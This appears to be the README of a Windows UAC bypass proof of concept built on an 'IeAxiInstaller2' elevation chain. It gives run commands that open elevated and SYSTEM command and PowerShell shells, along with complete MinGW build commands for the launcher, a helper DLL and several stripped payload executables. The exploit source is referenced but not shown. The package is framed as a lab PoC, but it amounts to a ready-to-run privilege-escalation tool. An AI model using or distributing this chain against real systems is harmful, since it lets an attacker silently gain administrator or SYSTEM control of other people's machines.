# IeAxi UAC Bypass Lab PoC

Standalone native proof of concept for the `IeAxiInstaller2` elevation chain.

Run it only from an interactive, non-elevated terminal belonging to a split-token local administrator. An unexpected UAC dialog means the test failed and must be declined.

## Bundle layout

```text
bin/   prebuilt Windows x64 PoC bundle
src/   complete C sources used to build it
docs/  validation report and limitations
```

Keep all files from `bin/` in the same directory on Windows. The wrapper looks up its helper and fixed payloads as sibling files.
(Since it's a quick PoC, i didn't make an --url options where it downloads the stuff it needs)

## Usage

```powershell
cd .\bin
.\ieaxi-uac-lab.exe --poc --verbose
.\ieaxi-uac-lab.exe --shell --title "FOR THE CHURCH <3"
.\ieaxi-uac-lab.exe --ps --title "Elevated PowerShell"
.\ieaxi-uac-lab.exe --system-poc --verbose
.\ieaxi-uac-lab.exe --system-shell --title "SYSTEM cmd"
.\ieaxi-uac-lab.exe --system-ps --title "SYSTEM PowerShell"
```

`--poc` and `--system-poc` are the repeatable evidence modes.
They write token details to fixed files under `C:\Users\Public`.
`--verbose` streams the helper log after execution.
Interactive modes open a fixed shell selected at build time.

## Build

Build on Linux with MinGW-w64:

```bash
mkdir -p bin

x86_64-w64-mingw32-gcc -std=c11 -O2 -Wall -Wextra -Werror -municode \
  -o bin/ieaxi-uac-lab.exe src/ieaxi_uac_lab.c \
  -lkernel32 -ladvapi32

x86_64-w64-mingw32-gcc -shared \
  -o bin/elevate_helper_lab.dll src/elevate_helper.c \
  -lole32 -loleaut32 -lkernel32 -lshell32 -Os -fno-ident \
  -Wl,--kill-at,--enable-stdcall-fixup

x86_64-w64-mingw32-gcc -Os -fno-ident -fno-builtin \
  -fno-stack-protector -nostdlib -Wl,--subsystem,windows -Wl,-e,entry \
  -o bin/payload_token_probe.exe src/payload_token_probe.c \
  -lkernel32 -ladvapi32

x86_64-w64-mingw32-gcc -Os -fno-ident -fno-builtin \
  -fno-stack-protector -nostdlib -Wl,--subsystem,windows -Wl,-e,entry \
  -o bin/payload_shell_probe.exe src/payload_shell_probe.c \
  -lkernel32 -ladvapi32

x86_64-w64-mingw32-gcc -Os -fno-ident -fno-builtin \
  -fno-stack-protector -nostdlib -Wl,--subsystem,windows -Wl,-e,entry \
  -o bin/payload_ps_probe.exe src/payload_ps_probe.c \
  -lkernel32 -ladvapi32

for mode in POC SHELL PS; do
  lower=$(printf '%s' "$mode" | tr '[:upper:]' '[:lower:]')
  x86_64-w64-mingw32-gcc -Os -Wall -Wextra -Werror -fno-ident \
    -fno-builtin -fno-stack-protector -nostdlib \
    -Wl,--subsystem,windows -Wl,-e,entry -D"SYSTEM_MODE_${mode}" \
    -o "bin/payload_system_${lower}.exe" \
    src/payload_system_launcher.c -lkernel32 -ladvapi32
done

x86_64-w64-mingw32-strip -s bin/*.exe bin/*.dll
```
(I should make a Make file but whatever lol, just copy & paste)

See [docs/REPORT.md](docs/REPORT.md) for the validated environment, evidence,
implementation outline, and current limits.
